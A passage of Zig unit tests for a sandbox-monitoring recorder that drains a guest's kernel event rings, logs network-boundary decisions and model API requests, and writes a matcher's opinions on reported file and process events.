    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .moments = true });
    defer link.destroy();
    var t = try TestRings.make();
    link.diskAt(0);
    // The rings on pages of their own, as libkrun maps the guest's memory.
    const len = std.mem.alignForward(usize, t.region.len, std.heap.pageSize());
    const raw = c.mmap(null, len, .{ .READ = true, .WRITE = true }, .{ .TYPE = .PRIVATE, .ANONYMOUS = true }, -1, 0);
    try testing.expect(raw != c.MAP_FAILED);
    const pages: [*]align(8) u8 = @ptrCast(@alignCast(raw));
    @memcpy(pages[0..t.region.len], t.region);
    const on_heap = t.region;
    t.region = pages[0..on_heap.len];
    testing.allocator.free(on_heap);
    link.readsRings(t.region);
    var reader = try ring_drain.Reader.init(t.region);
    t.write(0, t.reserve(0), 10);
    t.read(&reader, link);
    // Written, and not read before the pages go.
    t.write(0, t.reserve(0), 11);
    try testing.expectEqual(@as(c_int, 0), c.munmap(@alignCast(raw), len));
    link.ringsUnmapped();
    link.diskAt(2);
    try testing.expectEqualStrings("m0, 10@0, gap 1, m2, ", try kernelSays(link, &out));
}

test "a guest that never writes a report it reserved, says its ring is further on than it can be, or whose rings do not read holds up no mark past its time" {
    var out: std.ArrayList(u8) = .empty;
    defer out.deinit(testing.allocator);
    for ([_]enum { unwritten, no_pin_left, forged, unreadable }{ .unwritten, .no_pin_left, .forged, .unreadable }) |how| {
        errdefer std.debug.print("{t}: {s}\n", .{ how, out.items });
        const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .moments = true, .moment_wait_ms = std.math.maxInt(u32) });
        defer link.destroy();
        var t = try TestRings.make();
        defer testing.allocator.free(t.region);
        link.diskAt(0);
        if (how == .unreadable) t.region[8] = 9;
        link.readsRings(t.region);
        var reader: ?ring_drain.Reader = ring_drain.Reader.init(t.region) catch null;
        var held: u32 = 0;
        switch (how) {
            .unwritten => held = t.reserve(0),
            .no_pin_left => {
                held = t.reserve(0);
                // As when every place it may pass over is one it already did.
                reader.?.pins[0] = .{ .items = @splat(.{ .from = 0, .end = 1, .header_unseen = false }), .len = ring_drain.pins_cap };
            },
            // As far on as a number of 32 bits says: two whole rings.
            .forged => t.head(1, 1 + 2 * TestRings.nslots),
            .unreadable => _ = t.reserve(0),
        }
        link.diskAt(1);
        for (0..2) |_| if (reader) |*r| t.read(r, link) else link.ringsRead(null);
        switch (how) {
            // Nothing of a head like that is waited for.
            .forged => {
                try testing.expectEqualStrings("m0, m1, ", try kernelSays(link, &out));
                link.readsRings(null);
                continue;
            },
            else => try testing.expectEqualStrings("m0, ", try kernelSays(link, &out)),
        }
        // Its time is up.
        link.opts.moment_wait_ms = 0;
        if (reader) |*r| t.read(r, link) else link.ringsRead(null);
        try testing.expectEqualStrings("m0, gap 1, m1 late unread, ", try kernelSays(link, &out));
        // Once written it still came before the checkpoint, and one after it did not.
        if (how == .unwritten) {
            t.write(0, held, 10);
            t.write(0, t.reserve(0), 11);
            t.read(&reader.?, link);
            try testing.expectEqualStrings("m0, gap 1, m1 late unread, 10@0, 11@1, ", try kernelSays(link, &out));
        }
        link.readsRings(null);
        try testing.expectEqual(@as(usize, 0), link.moments_len);
    }
}

test "more checkpoints than the link keeps the moments of, taken while one report holds up the rings: the last mark goes in, and no report names a checkpoint nobody knows it came after" {
    var out: std.ArrayList(u8) = .empty;
    defer out.deinit(testing.allocator);
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .moments = true, .moment_wait_ms = std.math.maxInt(u32) });
    defer link.destroy();
    var t = try TestRings.make();
    defer testing.allocator.free(t.region);
    link.diskAt(0);
    link.readsRings(t.region);
    var reader = try ring_drain.Reader.init(t.region);
    const held = t.reserve(0);
    for (1..moments_max + 3) |id| {
        link.diskAt(id);
        // It is read, but for the ring that is held up.
        t.write(1, t.reserve(1), @intCast(100 + id));
        t.read(&reader, link);
        if (id == 6) reader.stalls[0] = 0;
        if (id == 12) reader.stalls[0] = 0;
    }
    const s = &link.streams[indexOf(.kernel_ring)];
    for (0..s.len) |i| try testing.expect(std.mem.indexOf(u8, s.body(s.at(i)), "\"pid\":10,") == null);
    t.write(0, held, 10);
    t.read(&reader, link);
    const said = try kernelSays(link, &out);
    errdefer std.debug.print("{s}\n", .{said});
    // Each report of the other ring names its own checkpoint, and the one held up none.
    for (1..moments_max + 3) |id| {
        var buf: [32]u8 = undefined;
        try testing.expect(std.mem.indexOf(u8, said, try std.fmt.bufPrint(&buf, " {d}@{d}, ", .{ 100 + id, id })) != null);
    }
    try testing.expect(std.mem.indexOf(u8, said, " 10@") == null);
    try testing.expect(std.mem.endsWith(u8, said, "gap 1, m18 late, "));
    try testing.expectEqual(@as(usize, 0), link.moments_len);
    link.readsRings(null);
}

test "nine thousand files made at once, told in one write with no time to send any, are all in the record" {
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .moments = true });
    defer link.destroy();
    link.diskAt(1);
    // Their folder too, and what the observer could not see in between: 9,615 lines in all.
    for (0..9_615) |i| {
        if (i % 16 == 15) {
            _ = link.diskEvent(.{ .gap = .{ .reason = .table_full, .block = i } }, null);
        } else _ = link.diskEvent(.{ .fact = .{ .commit = 9, .fact = .{ .op = .create, .file = .{ .dev = 1, .ino = 1_000_000 + i, .gen = 2 }, .size = 4096, .mode = 0o100644 }, .checksum_unchecked = false } }, null);
    }
    const tap = link.snapshot(.disk_tap);
    try testing.expectEqual(@as(u64, 0), tap.dropped);
    try testing.expectEqual(@as(usize, 9_616), tap.len);
}

test "a line as long as a source gives still names its checkpoint, and is kept" {
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .moments = true });
    defer link.destroy();
    link.diskAt(std.math.maxInt(u64));
    const before = link.snapshot(.boundary);
    // As many bytes as a line may take with its kind, then one more.
    const start = "{\"kind\":\"lookup\",\"name\":\"";
    var text: [2 * line_max]u8 = undefined;
    const around = 1 + "lookup".len + "{\"name\":\"\"}".len;
    const room = line_max - around;
    for ([_]usize{ room, room + 1 }, [_]u64{ 0, 1 }) |len, lost| {
        const hook = link.boundaryHook();
        @memcpy(text[0..start.len], start);
        @memset(text[start.len..][0..len], 'n');
        @memcpy(text[start.len + len ..][0..2], "\"}");
        hook.line_fn(hook.ctx, text[0 .. start.len + len + 2]);
        try testing.expectEqual(before.dropped + lost, link.snapshot(.boundary).dropped);
    }
    const s = &link.streams[indexOf(.boundary)];
    try testing.expectEqual(@as(usize, 2), s.len);
    try testing.expect(std.mem.endsWith(u8, s.body(s.at(1)), "nnn\",\"since\":18446744073709551615}"));
}

test "a line of the boundary's with no field of its own reads, and names its checkpoint" {
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .moments = true });
    defer link.destroy();
    const hook = link.boundaryHook();
    const s = &link.streams[indexOf(.boundary)];
    // Its kind, and the fields every line of the boundary has, which the record says itself.
    const line = "{\"t\":1,\"computer\":\"x\",\"kind\":\"lookup\"}";
    hook.line_fn(hook.ctx, line);
    link.diskAt(3);
    hook.line_fn(hook.ctx, line);
    try testing.expectEqual(@as(usize, 3), s.len);
    try testing.expectEqualStrings("\x06lookup{}", s.body(s.at(0)));
    try testing.expectEqualStrings("\x06lookup{\"since\":3}", s.body(s.at(2)));
}

test "an opinion is one line naming the matcher, the fact and what it decided" {
    var buf: [512]u8 = undefined;
    try testing.expectEqualStrings(
        "{\"classifier\":\"matcher\",\"version\":1,\"process\":7,\"fact_index\":3,\"fact_line\":12,\"fact_source\":\"disk_tap\",\"opinion\":{\"matched\":2}}\n",
        opinionLine(&buf, 7, 3, .{ .count = null, .n = 12 }, .disk_tap, .{ .matched = 2 }) orelse return error.TestUnexpectedResult,
    );
    try testing.expectEqualStrings(
        "{\"classifier\":\"matcher\",\"version\":1,\"process\":7,\"fact_index\":0,\"fact_line\":1,\"fact_count\":5,\"fact_source\":\"disk_tap\",\"opinion\":{\"unattributed\":\"no_report\"}}\n",
        opinionLine(&buf, 7, 0, .{ .count = 5, .n = 1 }, .disk_tap, .{ .unattributed = .no_report }) orelse return error.TestUnexpectedResult,
    );
    try testing.expectEqualStrings(
        "{\"classifier\":\"matcher\",\"version\":1,\"process\":7,\"fact_index\":0,\"fact_line\":0,\"fact_source\":\"disk_tap\",\"opinion\":\"unverified_touched\"}\n",
        opinionLine(&buf, 7, 0, null, .disk_tap, .unverified_touched) orelse return error.TestUnexpectedResult,
    );
}

test "a flood of ordinary lines leaves the room kept for the lines that must not be crowded out" {
    var n = try Numbered.init(testing.allocator, 1024, 8);
    defer n.deinit(testing.allocator);
    // Ordinary lines take three quarters of the entries, then are dropped with their numbers.
    for (0..10) |_| n.put("file", "{}");
    try testing.expectEqual(@as(usize, 6), n.len);
    try testing.expectEqual(@as(u64, 4), n.dropped);
    // A kept line still finds room, in order after them.
    n.putAs("process", "{\"op\":\"exec\"}", .kept);
    n.putAs("process", "{\"op\":\"exit\"}", .kept);
    try testing.expectEqual(@as(usize, 8), n.len);
    try testing.expectEqual(@as(u64, 12), n.at(7).n);
    try testing.expectEqualStrings("\x07process{\"op\":\"exit\"}", n.body(n.at(7)));
    // The bytes too: lines too large for the free part of the ring but its kept quarter.
    var b = try Numbered.init(testing.allocator, 500, 64);
    defer b.deinit(testing.allocator);
    const big: [90]u8 = @splat('a');
    const fields = "{\"x\":\"" ++ big ++ "\"}";
    for (0..4) |_| b.put("file", fields);
    try testing.expectEqual(@as(usize, 3), b.len);
    b.putAs("host_reached", fields, .kept);
    try testing.expectEqual(@as(usize, 4), b.len);
}

test "a flood of the kernel's file reports never crowds out a process's life, and the boundary's decisions keep their room" {
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .entries_max = 64, .disk_scale = 1 });
    defer link.destroy();
    const tap = link.kernelTap();
    var r: ring_drain.Record = .{ .ring = .file, .seq = 0, .kind = .write, .flags = 0, .gap_before = 0, .gap_more = false, .generation = 0, .stale = false, .ts = 0, .pid = 9, .pser = 12, .ino = 5, .gen = 1, .tid = 3, .dev = 1, .aux32 = 0, .aux = 0, .text = "", .text_whole = true, .passed_over_before = 0 };
    for (0..500) |_| tap.record(tap.ctx, &r);
    r.ring = .proc;
    r.kind = .exit;
    tap.record(tap.ctx, &r);
    const k = link.snapshot(.kernel_ring);
    try testing.expectEqual(@as(u64, 501), k.next_n - 1);
    try testing.expectEqual(@as(u64, 501), k.at(k.len - 1).n);
    try testing.expect(std.mem.indexOf(u8, k.body(k.at(k.len - 1)), "\"op\":\"exit\"") != null);
    // The boundary: four times the room, and a decision after a flood of other lines is kept.
    const hook = link.boundaryHook();
    for (0..400) |_| hook.line_fn(hook.ctx, "{\"t\":1,\"computer\":\"x\",\"kind\":\"lookup\",\"name\":\"a.example\",\"type\":1,\"answer\":\"allowed\"}");
    hook.line_fn(hook.ctx, "{\"t\":1,\"computer\":\"x\",\"kind\":\"connection\",\"id\":1,\"host\":\"a.example\",\"way\":\"refused\",\"why\":\"not-allowed\"}");
    const bnd = link.snapshot(.boundary);
    try testing.expectEqual(@as(usize, 256), bnd.entries.len);
    try testing.expect(bnd.dropped > 0);
    try testing.expectEqual(@as(u64, 401), bnd.at(bnd.len - 1).n);
}

test "a request the boundary routed to a reading map keeps its room after a flood of other lines; one it did not route does not" {
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .entries_max = 64, .disk_scale = 1 });
    defer link.destroy();
    const hook = link.boundaryHook();
    for (0..400) |_| hook.line_fn(hook.ctx, "{\"t\":1,\"computer\":\"x\",\"kind\":\"lookup\",\"name\":\"a.example\",\"type\":1,\"answer\":\"allowed\"}");
    hook.line_fn(hook.ctx, "{\"t\":1,\"computer\":\"x\",\"id\":3,\"request\":1,\"kind\":\"request\",\"method\":\"GET\",\"path\":\"/v1/models\",\"path_bytes\":10,\"swaps\":0,\"format\":\"\"}");
    hook.line_fn(hook.ctx, "{\"t\":1,\"computer\":\"x\",\"id\":3,\"request\":2,\"kind\":\"request\",\"method\":\"POST\",\"path\":\"/v1/messages\",\"path_bytes\":12,\"swaps\":0,\"format\":\"anthropic-messages\"}");
    const bnd = link.snapshot(.boundary);
    try testing.expect(bnd.dropped > 0);
    try testing.expectEqual(@as(u64, 402), bnd.at(bnd.len - 1).n);
    try testing.expect(std.mem.indexOf(u8, bnd.body(bnd.at(bnd.len - 1)), "\"format\":\"anthropic-messages\"") != null);
    try testing.expect(std.mem.indexOf(u8, bnd.body(bnd.at(bnd.len - 2)), "\"format\":\"\"") == null);
}

test "kept lines never waste room an ordinary line could take, and ordinary lines never take the kept quarter" {
    var n = try Numbered.init(testing.allocator, 1024, 8);
    defer n.deinit(testing.allocator);
    for (0..6) |_| n.putAs("process", "{}", .kept);
    // Two slots free: both taken by ordinary lines.
    n.put("file", "{}");
    n.put("file", "{}");
    try testing.expectEqual(@as(usize, 8), n.len);
    try testing.expectEqual(@as(u64, 0), n.dropped);
    try testing.expectEqual(@as(usize, 2), n.ordinary_len);
    // Acknowledged, the ordinary lines' room is theirs again; never past six of the eight.
    n.forget(8);
    try testing.expectEqual(@as(usize, 0), n.ordinary_len);
    try testing.expectEqual(@as(u64, 0), n.ordinary_bytes);
    for (0..8) |_| n.put("file", "{}");
    try testing.expectEqual(@as(usize, 6), n.len);
    try testing.expectEqual(@as(u64, 2), n.dropped);
    n.putAs("process", "{}", .kept);
    n.putAs("process", "{}", .kept);
    try testing.expectEqual(@as(usize, 8), n.len);
}

test "an ordinary line whose wrap would leave less than the kept quarter is dropped" {
    var n = try Numbered.init(testing.allocator, 100, 16);
    defer n.deinit(testing.allocator);
    const a41: [41]u8 = @splat('a');
    const b26: [26]u8 = @splat('b');
    const c36: [36]u8 = @splat('c');
    // Lines of 45 and 30 bytes: a kind of one byte, its length, and the fields.
    n.put("k", "{" ++ a41 ++ "}");
    n.put("k", "{" ++ b26 ++ "}");
    try testing.expectEqual(@as(usize, 2), n.len);
    try testing.expectEqual(@as(u64, 75), n.byte_hi);
    n.forget(1);
    // 40 bytes from 75 wrap: the 25 bytes at the end are skipped, and 5 would be left.
    n.put("k", "{" ++ c36 ++ "}");
    try testing.expectEqual(@as(usize, 1), n.len);
    try testing.expectEqual(@as(u64, 1), n.dropped);
    // The same line, kept, is taken.
    n.putAs("k", "{" ++ c36 ++ "}", .kept);
    try testing.expectEqual(@as(usize, 2), n.len);
}

test "no word of a line is left in the room let go, wherever in it the lines went" {
    const line = "{\"path\":\"/home/you/notes\"}";
    var room: [4096]u8 align(@alignOf(Numbered.Entry)) = @splat(0);
    // Short of the ring's end, up to it, and past it twice.
    for ([_]u64{ 3, 30, 80 }) |lines| {
        var held = std.heap.FixedBufferAllocator.init(&room);
        var n = try Numbered.init(held.allocator(), 1000, 16);
        for (1..lines + 1) |i| {
            n.put("file", line);
            // The recorder holds all but the last few.
            n.forget(i -| 4);
        }
        try testing.expectEqual(@as(u64, 0), n.dropped);
        try testing.expect(std.mem.find(u8, &room, "notes") != null);
        n.deinit(held.allocator());
        try testing.expectEqual(@as(?usize, null), std.mem.find(u8, &room, "notes"));
    }
}

test "B6 and B7: program.* accounts route as reports and tool_call facts classify as tool_call" {
    var scratch: [8 * 1024]u8 = undefined;
    var out: [4096]u8 = undefined;
    var kind_buf: [64]u8 = undefined;

    const prog = boundaryLine(&scratch, &out, &kind_buf, "{\"kind\":\"model\",\"side\":\"request\",\"fact\":\"program.messages=3\"}") orelse return error.TestUnexpectedResult;
    try testing.expect(prog.is_report);
    try testing.expectEqualStrings("program_account", prog.kind);

    const tool = boundaryLine(&scratch, &out, &kind_buf, "{\"kind\":\"model\",\"side\":\"reply\",\"fact\":\"tool_call index=0 runs=client kind=\\\"function\\\" id=\\\"c1\\\" name=\\\"bash\\\"\"}") orelse return error.TestUnexpectedResult;
    try testing.expect(!tool.is_report);
    try testing.expectEqualStrings("tool_call", tool.kind);

    const model = boundaryLine(&scratch, &out, &kind_buf, "{\"kind\":\"model\",\"side\":\"reply\",\"fact\":\"model_answered=\\\"claude-sonnet\\\"\"}") orelse return error.TestUnexpectedResult;
    try testing.expect(!model.is_report);
    try testing.expectEqualStrings("model_call", model.kind);
}

test "a connection's line says its keys, and one it does not say is absent" {
    var scratch: [1 << 14]u8 = undefined;
    var out: [1024]u8 = undefined;
    var kind_buf: [64]u8 = undefined;
    const start = "{\"kind\":\"connection\",\"id\":1,\"address\":\"1.1.1.1:443\",\"way\":\"passed\"";
    const said = boundaryLine(&scratch, &out, &kind_buf, start ++ ",\"isn\":0,\"sport\":0}").?.connection.?;
    try testing.expectEqual(@as(?u32, 0), said.isn);
    try testing.expectEqual(@as(?u16, 0), said.flow.sport);
    for ([_][]const u8{ "}", ",\"isn\":-1,\"sport\":65536}" }) |end| {
        var line: [160]u8 = undefined;
        const none = boundaryLine(&scratch, &out, &kind_buf, try std.fmt.bufPrint(&line, "{s}{s}", .{ start, end })).?.connection.?;
        try testing.expectEqual(@as(?u32, null), none.isn);
        try testing.expectEqual(@as(?u16, null), none.flow.sport);
    }
}

test "B16: kernel exit emits exit_code and rename emits structured name, old_name, old_dir" {
    var out: [1024]u8 = undefined;
    const exit_rec: ring_drain.Record = .{
        .ring = .proc,
        .seq = 1,
        .kind = .exit,
        .flags = 0,
        .gap_before = 0,
        .gap_more = false,
        .generation = 1,
        .stale = false,
        .ts = 1,
        .pid = 42,
        .pser = 7,
        .ino = 0,
        .gen = 0,
        .tid = 42,
        .dev = 0,
        .aux32 = 137,
        .aux = 0,
        .text = "",
        .text_whole = true,
        .passed_over_before = 0,
    };
    const exit_mapped = kernelLine(&out, &exit_rec) orelse return error.TestUnexpectedResult;
    try testing.expect(std.mem.indexOf(u8, exit_mapped.fields, "\"exit_code\":137") != null);

    var rename_payload: [32]u8 = undefined;
    @memcpy(rename_payload[0..8], "new\x00old\x00");
    std.mem.writeInt(u64, rename_payload[8..16], 999, .little);
    var ren_rec = exit_rec;
    ren_rec.ring = .file;
    ren_rec.kind = .rename;
    ren_rec.text = rename_payload[0..16];
    const ren_mapped = kernelLine(&out, &ren_rec) orelse return error.TestUnexpectedResult;
    try testing.expect(std.mem.indexOf(u8, ren_mapped.fields, "\"name\":\"new\"") != null);
    try testing.expect(std.mem.indexOf(u8, ren_mapped.fields, "\"old_name\":\"old\"") != null);
    try testing.expect(std.mem.indexOf(u8, ren_mapped.fields, "\"old_dir\":999") != null);
}

test "B20j: unowned file_change emits its block ranges" {
    var out: [1024]u8 = undefined;
    var fact: types.FileFact = .{ .op = .unowned };
    fact.ranges[0] = .{ .start = 100, .len = 4 };
    fact.ranges[1] = .{ .start = 205, .len = 2 };
    fact.range_count = 2;
    const fields = fileChange(&out, 7, &fact, false, null) orelse return error.TestUnexpectedResult;
    try testing.expect(std.mem.indexOf(u8, fields, "\"op\":\"unowned\"") != null);
    try testing.expect(std.mem.indexOf(u8, fields, "\"ranges\":[{\"start\":100,\"len\":4},{\"start\":205,\"len\":2}]") != null);
}

test "a report's opinion says whose line it names" {
    var td = try daemon.lock.TestDir.make();
    defer td.remove();
    const l = try Link.create(testing.allocator, "/nowhere", 7, .{});
    defer l.destroy();
    const ring = &l.streams[indexOf(.kernel_ring)];
    const m = try testing.allocator.create(matcher_mod.Matcher);
    defer testing.allocator.destroy(m);
    try m.init(1, 0, 7);
    const c0 = m.count();
    // The boundary's line of the same number is another line: the report's is the ring's.
    l.put(.boundary, "request", "{}");
    for (0..2) |i| {
        const place = ring.nextPlace();
        ring.put("exec", "{}");
        try m.report(.{ .count = c0, .n = 1 + i, .line = ring.keptAt(place), .pser = 10, .body = .{ .name = .{ .op = .create, .file = .{ .dev = 1, .ino = 100 + i, .gen = 1 }, .tid = 1, .entry = .{ .parent = 2, .name = try .of("f") } } } });
    }
    try m.commit(c0, 1, 10, 50, &.{});
    try m.delivered(c0, 1);
    try m.drained(c0, 10);
    _ = try m.decide();
    try m.finish();
    const Case = struct { said: []const u8, link: bool, count: ?u64 };
    var op = try Opinions.open(td.path(), 77);
    defer op.close();
    var pb: sys.PathBuf = undefined;
    const path = try sys.pathZ(&pb, "{s}/opinions.jsonl", .{td.path()});
    const report: matcher_mod.Said = said: {
        var at = m.untaken();
        while (m.next(&at)) |s| switch (s) {
            .report => |r| if (r.n == 2) break :said s,
            .fact => {},
        };
        return error.TestUnexpectedResult;
    };
    for ([_]Case{
        // The recorder named the count: the number is the record's.
        .{ .link = true, .count = 4, .said = "\"report_count\":4,\"report_n\":2,\"report_source\":\"kernel_ring\",\"opinion\"" },
        // It named none yet, and with no record the numbers are the matcher's own: no line's name.
        .{ .link = true, .count = null, .said = "\"report_count\":0,\"report_n\":2,\"opinion\"" },
        .{ .link = false, .count = 4, .said = "\"report_count\":0,\"report_n\":2,\"opinion\"" },
    }) |case| {
        ring.count = case.count;
        var buf: [512]u8 = undefined;
        const text = op.line(&buf, report, if (case.link) l else null) orelse return error.TestUnexpectedResult;
        try testing.expect(std.mem.indexOf(u8, text, case.said) != null);
    }
    ring.count = 4;
    op.catchUp(m, l);
    const file = try sys.readFileAlloc(testing.allocator, path, 16384);
    defer testing.allocator.free(file);
    try testing.expect(std.mem.indexOf(u8, file, "\"report_count\":4,\"report_n\":2,\"report_source\":\"kernel_ring\"") != null);
    // A line of a count lost since has no number, and names no source.
    ring.answer(.{ .stream = .kernel_ring, .what = .{ .ack = .{ .count = 4, .last = 2 } } }, l.process);
    ring.answer(.{ .stream = .kernel_ring, .what = .{ .stale = .{ .count = 4 } } }, l.process);
    var buf: [512]u8 = undefined;
    const lost = op.line(&buf, report, l) orelse return error.TestUnexpectedResult;
    try testing.expect(std.mem.indexOf(u8, lost, "\"report_count\":0,\"report_n\":0,\"opinion\"") != null);
}

test "B15: Opinions.catchUp writes both FactOpinion and ReportOpinion lines without mutating record" {
    var td = try daemon.lock.TestDir.make();
    defer td.remove();
    const root_path = td.path();

    var m = try testing.allocator.create(matcher_mod.Matcher);
    defer testing.allocator.destroy(m);
    try m.init(1, 0, 7);
    try m.procs.launch(1, "agent", "tok-123");
    const c0 = m.count();
    try m.report(.{ .count = c0, .n = 1, .pser = 10, .body = .{ .exec = .{ .argv = try .of("/usr/local/bin/ravine-run\x00--token\x00tok-123\x00agent\x00sh\x00") } } });
    // Report 1: matched name create
    const fk: types.FileKey = .{ .dev = 1, .ino = 100, .gen = 1 };
    const entry: types.Entry = .{ .parent = 2, .name = try .of("ok.txt") };
    try m.report(.{ .count = c0, .n = 2, .pser = 10, .body = .{ .name = .{ .op = .create, .file = fk, .tid = 1, .entry = entry } } });
    // Report 2: mismatched name create (never actually on disk)
    const fk_bad: types.FileKey = .{ .dev = 1, .ino = 101, .gen = 1 };
    try m.report(.{ .count = c0, .n = 3, .pser = 10, .body = .{ .name = .{ .op = .create, .file = fk_bad, .tid = 1, .entry = .{ .parent = 2, .name = try .of("ghost.txt") } } } });
    try m.commit(c0, 1, 10, 50, &.{.{ .op = .create, .file = fk, .entry = entry }});
    try m.delivered(c0, 1);
    try m.drained(c0, 10);
    _ = try m.decide();
    try m.finish();

    var op = try Opinions.open(root_path, 77);
    defer op.close();
    op.catchUp(m, null);

    var op_buf: sys.PathBuf = undefined;
    const op_path = try sys.pathZ(&op_buf, "{s}/opinions.jsonl", .{root_path});
    const text = try sys.readFileAlloc(testing.allocator, op_path, 16384);
    defer testing.allocator.free(text);

    // Must persist fact opinion AND matched + mismatch report opinions.
    try testing.expect(std.mem.indexOf(u8, text, "\"fact_index\":0") != null);
    try testing.expect(std.mem.indexOf(u8, text, "\"report_index\":1") != null);
    try testing.expect(std.mem.indexOf(u8, text, "\"opinion\":\"matched\"") != null);
    try testing.expect(std.mem.indexOf(u8, text, "\"report_index\":2") != null);
    try testing.expect(std.mem.indexOf(u8, text, "\"opinion\":\"mismatch\"") != null);

    // B4: a partial/failed write truncates opinions.jsonl back to the prior line offset.
    const partialFail = struct {
        fn f(fd: Fd, bytes: []const u8) sys.WriteError!void {
            _ = c.write(fd, bytes.ptr, @min(bytes.len, 12));
            return error.WriteFailed;
        }
    }.f;
    try testing.expect(!appendLineWith(op.fd, "{\"partial\":true}\n", partialFail));
    const after = try sys.readFileAlloc(testing.allocator, op_path, 16384);
    defer testing.allocator.free(after);
    try testing.expectEqualStrings(text, after);
}

test "events of the disk left out of a transaction take as many numbers, with no line" {
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .entries_max = 64, .disk_scale = 1 });
    defer link.destroy();
    const s = &link.streams[indexOf(.disk_tap)];
    _ = link.diskEvent(.{ .gap = .{ .reason = .structure, .commit = 3 } }, null);
    _ = link.diskEvent(.{ .gap = .{ .reason = .left_out, .commit = 3, .events = 4_000_000 } }, null);
    _ = link.diskEvent(.{ .commit = 3 }, null);
    _ = link.diskEvent(.{ .gap = .{ .reason = .structure, .commit = 4 } }, null);
    try testing.expectEqual(@as(usize, 2), s.len);
    try testing.expectEqual(@as(u64, 1), s.at(0).n);
    try testing.expectEqual(@as(u64, 4_000_002), s.at(1).n);
}

test "opinions of a session longer than the matcher's tables are all written, once, in order, and a write that fails is made again" {
    var td = try daemon.lock.TestDir.make();
    defer td.remove();
    const m = try testing.allocator.create(matcher_mod.Matcher);
    defer testing.allocator.destroy(m);
    try m.init(1, 0, 7);
    try m.procs.launch(1, "agent", "tok-123");
    try m.report(.{ .count = 0, .n = 0, .pser = 10, .body = .{ .exec = .{ .argv = try .of("/x/ravine-run\x00--token\x00tok-123\x00agent\x00") } } });
    var op = try Opinions.open(td.path(), 77);
    defer op.close();
    const steps = 9000;
    var n: u64 = 1;
    for (1..steps + 1) |i| {
        const tid: types.Tid = @intCast(i);
        const key: types.FileKey = .{ .dev = 1, .ino = 100 + i, .gen = 1 };
        try m.report(.{ .count = 0, .n = n, .pser = 10, .body = .{ .write = .{ .file = key, .tid = tid } } });
        try m.report(.{ .count = 0, .n = n + 1, .pser = 10, .body = .exit });
        n += 2;
        try m.drained(0, n);
        try m.commit(0, tid, n, 5 * i, &.{.{ .op = .write, .file = key }});
        try m.delivered(0, tid);
        _ = try m.decide();
        // For a while the file cannot be written: the opinions wait with the matcher.
        const fd = op.fd;
        if (i > 4000 and i < 4400) op.fd = -1;
        op.catchUp(m, null);
        op.fd = fd;
    }
    var buf: sys.PathBuf = undefined;
    const text = try sys.readFileAlloc(testing.allocator, try sys.pathZ(&buf, "{s}/opinions.jsonl", .{td.path()}), 16 << 20);
    defer testing.allocator.free(text);
    var facts: u64 = 0;
    var reports: u64 = 0;
    var it = std.mem.splitScalar(u8, text, '\n');
    while (it.next()) |line| {
        if (line.len == 0) continue;
        var want: [160]u8 = undefined;
        if (std.mem.indexOf(u8, line, "\"fact_index\"") != null) {
            const start = try std.fmt.bufPrint(&want, "{{\"classifier\":\"matcher\",\"version\":1,\"process\":77,\"fact_index\":{d},\"fact_line\":{d},\"fact_source\":\"disk_tap\",\"opinion\":{{\"matched\":1}}}}", .{ facts, 5 * (facts + 1) });
            try testing.expectEqualStrings(start, line);
            facts += 1;
        } else reports += 1;
    }
    try testing.expectEqual(@as(u64, steps), facts);
    try testing.expectEqual(@as(u64, 1 + 2 * steps), reports);
    try testing.expect(m.report_live < 1000);
}

/// What a flood of `connect` reports leaves in the opinions beside what the record took of them.
const Flood = struct { lines: u64, line_bytes: u64, opinions: u64, bytes: u64 };

/// `n` reports of `connect`, with an engine that takes `takes` lines for each thousand of them.
fn flood(n: u64, takes: usize) !Flood {
    var td = try daemon.lock.TestDir.make();
    defer td.remove();
    const l = try Link.create(testing.allocator, "/nowhere", 7, .{});
    defer l.destroy();
    const m = try testing.allocator.create(matcher_mod.Matcher);
    defer testing.allocator.destroy(m);
    try m.init(1, 0, 7);
    var op = try Opinions.open(td.path(), 77);
    defer op.close();
    const tap = l.kernelTap();
    const at = l.kernelLines();
    const s = &l.streams[indexOf(.kernel_ring)];
    var out: Flood = .{ .lines = 0, .line_bytes = 0, .opinions = 0, .bytes = 0 };
    const rec: ring_drain.Record = .{
        .ring = .file,
        .seq = 1,
        .kind = .connect,
        .flags = 0,
        .gap_before = 0,
        .gap_more = false,
        .generation = 1,
        .stale = false,
        .ts = 1,
        .pser = 10,
        .pid = 10,
        .ino = 0x01010101,
        .gen = 443 << 16,
        .tid = 0,
        .dev = 0,
        .aux32 = 6,
        .aux = 0,
        .text = "",
        .text_whole = true,
        .passed_over_before = 0,
    };
    for (0..n) |i| {
        const bytes = s.byte_hi;
        tap.record(tap.ctx, &rec);
        const place = at.line(at.ctx);
        out.line_bytes += s.byte_hi - bytes;
        try m.report(.{ .count = 0, .n = i, .pser = 10, .line = place, .body = .{ .connect = .{ .proto = .tcp, .flow = .{ .dst = 1, .dport = 443 } } } });
        if (i % 1000 != 999) continue;
        try m.drained(0, i + 1);
        _ = try m.decide();
        op.catchUp(m, l);
        if (takes > 0 and s.len > 0) s.forget(s.at(@min(takes, s.len) - 1).n);
    }
    out.lines = s.numbered - s.dropped;
    var buf: sys.PathBuf = undefined;
    const text = try sys.readFileAlloc(testing.allocator, try sys.pathZ(&buf, "{s}/opinions.jsonl", .{td.path()}), 1 << 30);
    defer testing.allocator.free(text);
    out.bytes = text.len;
    out.opinions = std.mem.countScalar(u8, text, '\n');
    return out;
}

test "the opinions grow no faster than the record: only a line the record took has one" {
    const reports = 2_000_000;
    for ([_]usize{ 0, 100 }) |takes| {
        const f = try flood(reports, takes);
        // The ring full, and what an engine that reads slowly made room for.
        try testing.expect(f.lines >= 3000 and f.lines < 4096 + reports / 1000 * takes);
        try testing.expectEqual(f.lines, f.opinions);
        try testing.expect(f.bytes < 2 * f.line_bytes);
    }
}

